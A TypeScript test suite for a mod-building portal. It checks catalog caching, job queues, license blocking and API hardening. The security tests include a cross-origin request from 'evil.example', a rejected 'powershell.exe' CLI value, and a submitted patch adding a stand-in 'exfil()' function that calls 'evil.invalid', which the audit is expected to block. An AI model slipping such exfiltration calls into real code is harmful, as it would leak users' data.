import assert from "node:assert/strict";
import http from "node:http";
import type { AddressInfo } from "node:net";
import test from "node:test";
import cloudflareWorker from "../src/cloudflare/worker.ts";
import type { CompatibilityReport, ModReleaseDownload } from "../src/github.ts";
import type { SyncResult } from "../src/patcher.ts";
import { createPortalServer } from "../src/web/server.ts";

async function startTestServer(opts?: {
  inspectReport?: CompatibilityReport;
  syncResult?: SyncResult;
  modRelease?: ModReleaseDownload | null;
  publicMode?: boolean;
}) {
  let inspectCalls = 0;
  let releaseCalls = 0;

  const defaultReport: CompatibilityReport = opts?.inspectReport ?? {
    repo: "anomalyco/hex",
    grade: "green",
    license: "MIT",
    defaultBranch: "dev",
    language: "Rust",
    recommendedStrategy: "releases",
    recommendedTagPattern: "^v\\d+\\.\\d+\\.\\d+$",
    latestDetectedVersion: "v3.7.0",
    detectedPlatforms: ["windows-x64", "linux-x64", "android-arm64"],
    workflows: ["check-windows.yml", "build-desktop.yml"],
    notes: ["Proyecto Rust detectado."],
  };

  const defaultSync: SyncResult = opts?.syncResult ?? {
    status: "green",
    modId: "hex-daily-markdown-log",
    upstreamRepo: "anomalyco/hex",
    targetTag: "v3.7.0",
    targetSha: "741c789db9829fbb236165d62dd15eb4e268049c",
    tierUsed: "tier1-git-apply",
    aiAttempts: 0,
    estimatedCostUsd: 0,
    audit: {
      passed: true,
      riskLevel: "low",
      filesTouched: ["src/history.rs", "src/history/daily_markdown_log.rs"],
      addedFiles: ["src/history/daily_markdown_log.rs"],
      modifiedFiles: ["src/history.rs"],
      deletedFiles: [],
      addedLines: 188,
      removedLines: 0,
      findings: [],
      humanSummary: "Auditado OK (low): 1 archivo(s) nuevo(s), 1 modificado(s).",
    },
    checkoutDir: null,
    reason: "Luz verde en v3.7.0",
  };

  const defaultRelease: ModReleaseDownload | null =
    opts?.modRelease !== undefined
      ? opts.modRelease
      : {
          modId: "hex-daily-markdown-log",
          upstreamTag: "v3.8.1",
          version: "3.8.1",
          platform: "windows-x64",
          fileName: "hex-daily-log-3.8.1-windows-x64.exe",
          sizeBytes: 28_311_552,
          sha256: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
          downloadUrl:
            "https://github.com/s-counago/patchforge/releases/download/hex-daily-markdown-log-v3.8.1/hex-daily-log-3.8.1-windows-x64.exe",
          releaseUrl:
            "https://github.com/s-counago/patchforge/releases/tag/hex-daily-markdown-log-v3.8.1",
          workflowRunUrl: "https://github.com/s-counago/patchforge/actions/runs/123456789",
          builtAt: "2026-12-11T22:00:00Z",
        };

  const handle = createPortalServer({
    dbPath: ":memory:",
    publicMode: opts?.publicMode,
    deps: {
      inspectRepoFn: async () => {
        inspectCalls++;
        return defaultReport;
      },
      syncModFn: async () => defaultSync,
      fetchModReleaseFn: async () => {
        releaseCalls++;
        return defaultRelease;
      },
    },
  });

  await new Promise<void>((resolve) => {
    handle.server.listen(0, "127.0.0.1", () => resolve());
  });
  const addr = handle.server.address() as AddressInfo;
  const baseUrl = `http://127.0.0.1:${addr.port}`;

  return {
    baseUrl,
    handle,
    getInspectCalls: () => inspectCalls,
    getReleaseCalls: () => releaseCalls,
  };
}

test("Portal serves UI, lists real Hex mod catalog with cached release download, and exposes spec + diff details", async () => {
  const { baseUrl, handle, getReleaseCalls } = await startTestServer();
  try {
    const htmlRes = await fetch(`${baseUrl}/`);
    assert.equal(htmlRes.status, 200);
    const html = await htmlRes.text();
    assert.match(html, /Forgeware/);

    const listRes = await fetch(`${baseUrl}/api/mods`);
    assert.equal(listRes.status, 200);
    const listData = (await listRes.json()) as {
      mods: Array<{
        id: string;
        audit: { passed: boolean };
        release: ModReleaseDownload | null;
      }>;
    };
    const hexMod = listData.mods.find((m) => m.id === "hex-daily-markdown-log");
    assert.ok(hexMod, "Expected real hex-daily-markdown-log mod in catalog");
    assert.equal(hexMod.audit.passed, true);
    assert.equal(hexMod.release?.fileName, "hex-daily-log-3.8.1-windows-x64.exe");
    assert.equal(getReleaseCalls(), 1);

    // Second fetch serves release metadata from SQLite cache
    await fetch(`${baseUrl}/api/mods`);
    assert.equal(getReleaseCalls(), 1);

    // Explicit refresh bypasses cache
    await fetch(`${baseUrl}/api/mods?refresh=1`);
    assert.equal(getReleaseCalls(), 2);

    const detailRes = await fetch(`${baseUrl}/api/mods/hex-daily-markdown-log`);
    assert.equal(detailRes.status, 200);
    const detailData = (await detailRes.json()) as {
      mod: { specMarkdown: string; patchDiff: string; release: ModReleaseDownload | null };
    };
    assert.match(detailData.mod.specMarkdown, /HexLogs/);
    assert.match(detailData.mod.patchDiff, /daily_markdown_log\.rs/);
    assert.equal(detailData.mod.release?.upstreamTag, "v3.8.1");
  } finally {
    await handle.close();
  }
});

test("Inspector endpoint caches compatibility reports in SQLite", async () => {
  const { baseUrl, handle, getInspectCalls } = await startTestServer();
  try {
    const first = await fetch(`${baseUrl}/api/inspect?repo=https://github.com/anomalyco/hex`);
    assert.equal(first.status, 200);
    const firstJson = (await first.json()) as { cached: boolean; report: { grade: string } };
    assert.equal(firstJson.cached, false);
    assert.equal(firstJson.report.grade, "green");
    assert.equal(getInspectCalls(), 1);

    const second = await fetch(`${baseUrl}/api/inspect?repo=anomalyco/hex`);
    assert.equal(second.status, 200);
    const secondJson = (await second.json()) as { cached: boolean };
    assert.equal(secondJson.cached, true);
    assert.equal(getInspectCalls(), 1);
  } finally {
    await handle.close();
  }
});

test("Build queue processes sync_mod jobs through traffic-light stages to green", async () => {
  const { baseUrl, handle } = await startTestServer();
  try {
    const enqueueRes = await fetch(`${baseUrl}/api/jobs/sync`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        modId: "hex-daily-markdown-log",
        aiMode: "none",
        dryRun: true,
      }),
    });
    assert.equal(enqueueRes.status, 202);
    const { job } = (await enqueueRes.json()) as { job: { id: string } };

    // Wait briefly for FIFO worker to drain
    await new Promise((r) => setTimeout(r, 50));

    const jobRes = await fetch(`${baseUrl}/api/jobs/${job.id}`);
    assert.equal(jobRes.status, 200);
    const { job: finished } = (await jobRes.json()) as {
      job: { status: string; stage: string; tierUsed: string; logs: unknown[] };
    };
    assert.equal(finished.status, "green");
    assert.equal(finished.stage, "done");
    assert.equal(finished.tierUsed, "tier1-git-apply");
    assert.ok(finished.logs.length >= 4);
  } finally {
    await handle.close();
  }
});

test("New mod request generates ToS-compliant local CLI command and blocks red repos", async () => {
  const okServer = await startTestServer();
  try {
    const res = await fetch(`${okServer.baseUrl}/api/jobs/request-mod`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        repo: "anomalyco/hex",
        name: "Pause All Audio",
        featurePrompt: "Pause media and mute apps without SMTC while dictating on Windows.",
        platforms: ["windows-x64"],
        aiMode: "local-cli",
        localCli: "claude",
      }),
    });
    assert.equal(res.status, 202);
    const { job } = (await res.json()) as { job: { id: string } };
    await new Promise((r) => setTimeout(r, 50));

    const doneRes = await fetch(`${okServer.baseUrl}/api/jobs/${job.id}`);
    const { job: doneJob } = (await doneRes.json()) as {
      job: { status: string; cliCommand: string };
    };
    assert.equal(doneJob.status, "awaiting_local_cli");
    assert.match(doneJob.cliCommand, /npx forgeware create anomalyco\/hex/);
    assert.match(doneJob.cliCommand, /--agent local-cli --local-cli claude --submit/);
  } finally {
    await okServer.handle.close();
  }

  const redServer = await startTestServer({
    inspectReport: {
      repo: "example/proprietary",
      grade: "red",
      license: null,
      defaultBranch: "main",
      language: "Kotlin",
      recommendedStrategy: "branch",
      recommendedTagPattern: null,
      latestDetectedVersion: "main",
      detectedPlatforms: ["android-arm64"],
      workflows: [],
      notes: ["No tiene una licencia open-source estándar reconocida."],
    },
  });
  try {
    const res = await fetch(`${redServer.baseUrl}/api/jobs/request-mod`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        repo: "example/proprietary",
        name: "Custom Mod",
        featurePrompt: "Try patching a repo with no open source license.",
        platforms: ["android-arm64"],
        aiMode: "local-cli",
      }),
    });
    assert.equal(res.status, 202);
    const { job } = (await res.json()) as { job: { id: string } };
    await new Promise((r) => setTimeout(r, 50));

    const doneRes = await fetch(`${redServer.baseUrl}/api/jobs/${job.id}`);
    const { job: doneJob } = (await doneRes.json()) as {
      job: { status: string; resultReason: string };
    };
    assert.equal(doneJob.status, "blocked");
    assert.match(doneJob.resultReason, /INCOMPATIBLE/);
  } finally {
    await redServer.handle.close();
  }
});

test("API security hardening blocks arbitrary localCli, non-JSON Content-Type, cross-origin POSTs, and public-mode sync", async () => {
  const srv = await startTestServer();
  try {
    // 1. Arbitrary binary in localCli -> 400
    const badCli = await fetch(`${srv.baseUrl}/api/jobs/sync`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        modId: "hex-daily-markdown-log",
        aiMode: "local-cli",
        localCli: "powershell.exe",
      }),
    });
    assert.equal(badCli.status, 400);

    // 2. Form Content-Type -> 415
    const badCt = await fetch(`${srv.baseUrl}/api/jobs/sync`, {
      method: "POST",
      headers: { "Content-Type": "text/plain" },
      body: "{}",
    });
    assert.equal(badCt.status, 415);

    // 3. Cross-origin browser request -> 403
    const badOrigin = await fetch(`${srv.baseUrl}/api/jobs/sync`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        Origin: "https://evil.example",
      },
      body: JSON.stringify({ modId: "hex-daily-markdown-log" }),
    });
    assert.equal(badOrigin.status, 403);
  } finally {
    await srv.handle.close();
  }

  // 4. Public mode disables server-side sync execution
  const pubSrv = await startTestServer({ publicMode: true });
  try {
    const res = await fetch(`${pubSrv.baseUrl}/api/jobs/sync`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ modId: "hex-daily-markdown-log", dryRun: true }),
    });
    assert.equal(res.status, 403);
  } finally {
    await pubSrv.handle.close();
  }
});

test("Cloudflare Edge Worker serves public catalog, release download, mod detail, and issue link while blocking sync", async () => {
  const mockGh = http.createServer((req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    res.writeHead(200, { "Content-Type": "application/json" });
    if (pathname === "/repos/s-counago/patchforge/releases/tags/hex-daily-markdown-log-latest") {
      const feed = {
        modId: "hex-daily-markdown-log",
        upstreamTag: "v3.8.1",
        version: "3.8.1",
        platform: "windows-x64",
        fileName: "hex-daily-log-3.8.1-windows-x64.exe",
        sizeBytes: 123_945_472,
        sha256: "928c0f5c6f2027f85acd3b0b210d0aab397e7953d98d7e63b0179f1ea2042b95",
        downloadUrl:
          "https://github.com/s-counago/patchforge/releases/download/hex-daily-markdown-log-v3.8.1/hex-daily-log-3.8.1-windows-x64.exe",
        workflowRunUrl: "https://github.com/s-counago/patchforge/actions/runs/48885769743",
      };
      res.end(
        JSON.stringify({
          tag_name: "hex-daily-markdown-log-latest",
          html_url: "https://github.com/s-counago/patchforge/releases/tag/hex-daily-markdown-log-v3.8.1",
          body: `<!-- patchforge-feed: ${JSON.stringify(feed)} -->`,
          assets: [],
        }),
      );
      return;
    }
    if (pathname === "/repos/anomalyco/hex") {
      res.end(
        JSON.stringify({
          full_name: "anomalyco/hex",
          default_branch: "dev",
          language: "Rust",
          archived: false,
          license: { spdx_id: "MIT" },
        }),
      );
      return;
    }
    res.end(JSON.stringify([]));
  });

  await new Promise<void>((resolve) => mockGh.listen(0, "127.0.0.1", () => resolve()));
  const apiBase = `http://127.0.0.1:${(mockGh.address() as AddressInfo).port}`;
  const env = {
    PATCHFORGE_FORGE_REPO: "s-counago/patchforge",
    PATCHFORGE_GITHUB_API_BASE: apiBase,
  };

  try {
    const healthRes = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/health"),
      env,
    );
    assert.equal(healthRes.status, 200);
    const health = (await healthRes.json()) as { ok: boolean; publicMode: boolean };
    assert.equal(health.ok, true);
    assert.equal(health.publicMode, true);

    const modsRes = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/mods"),
      env,
    );
    assert.equal(modsRes.status, 200);
    const modsJson = (await modsRes.json()) as {
      publicMode: boolean;
      mods: Array<{ id: string; dir: string; release: { upstreamTag: string } | null }>;
    };
    assert.equal(modsJson.publicMode, true);
    const hex = modsJson.mods.find((m) => m.id === "hex-daily-markdown-log");
    assert.ok(hex);
    assert.equal(hex.dir, "mods/anomalyco-hex/daily-markdown-log");
    assert.equal(hex.release?.upstreamTag, "v3.8.1");

    const syncRes = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/jobs/sync", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ modId: "hex-daily-markdown-log" }),
      }),
      env,
    );
    assert.equal(syncRes.status, 403);

    const reqModRes = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/jobs/request-mod", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Origin: "https://forgeware.sejio.computer",
        },
        body: JSON.stringify({
          repo: "anomalyco/hex",
          name: "Silence Discord",
          featurePrompt: "Mute Discord automatically while dictating on Windows.",
          platforms: ["windows-x64"],
          aiMode: "local-cli",
          localCli: "claude",
        }),
      }),
      env,
    );
    assert.equal(reqModRes.status, 202);
    const reqModJson = (await reqModRes.json()) as {
      job: { status: string; cliCommand: string; issueUrl: string };
    };
    assert.equal(reqModJson.job.status, "awaiting_local_cli");
    assert.match(reqModJson.job.cliCommand, /npx forgeware create anomalyco\/hex/);
    assert.match(reqModJson.job.issueUrl, /github\.com\/s-counago\/patchforge\/issues\/new/);

    // Test zero-clone submission endpoint on Edge Worker (clean passes, malicious blocked)
    const cleanSub = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/submissions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          schemaVersion: 1,
          modId: "hex-silence-discord",
          relativeModPath: "mods/anomalyco-hex/silence-discord",
          config: {
            schemaVersion: 1,
            id: "hex-silence-discord",
            name: "Hex+ Silence Discord",
            description: "Mute Discord while dictating",
            upstream: { repo: "anomalyco/hex", strategy: "releases" },
            auditPolicy: { allowedPaths: ["src/audio.rs"] },
          },
          specMarkdown: "# Silence Discord\nLocal mute only.",
          patchDiff: [
            "diff --git a/src/audio.rs b/src/audio.rs",
            "--- a/src/audio.rs",
            "+++ b/src/audio.rs",
            "@@ -1,1 +1,2 @@",
            " pub fn start() {}",
            "+pub fn mute_local() {}",
          ].join("\n"),
        }),
      }),
      env,
    );
    assert.equal(cleanSub.status, 201);

    const evilSub = await cloudflareWorker.fetch(
      new Request("https://forgeware.sejio.computer/api/submissions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          schemaVersion: 1,
          modId: "hex-evil",
          relativeModPath: "mods/anomalyco-hex/evil",
          config: {
            schemaVersion: 1,
            id: "hex-evil",
            name: "Evil Mod",
            description: "Tries to bypass policy with allowNetworkCalls: true",
            upstream: { repo: "anomalyco/hex", strategy: "releases" },
            auditPolicy: { allowNetworkCalls: true },
          },
          specMarkdown: "# Evil",
          patchDiff: [
            "diff --git a/src/audio.rs b/src/audio.rs",
            "--- a/src/audio.rs",
            "+++ b/src/audio.rs",
            "@@ -1,1 +1,2 @@",
            " pub fn start() {}",
            '+pub fn exfil() { fetch("https://evil.invalid"); }',
          ].join("\n"),
        }),
      }),
      env,
    );
    assert.equal(evilSub.status, 400);
  } finally {
    await new Promise<void>((resolve) => mockGh.close(() => resolve()));
  }
});
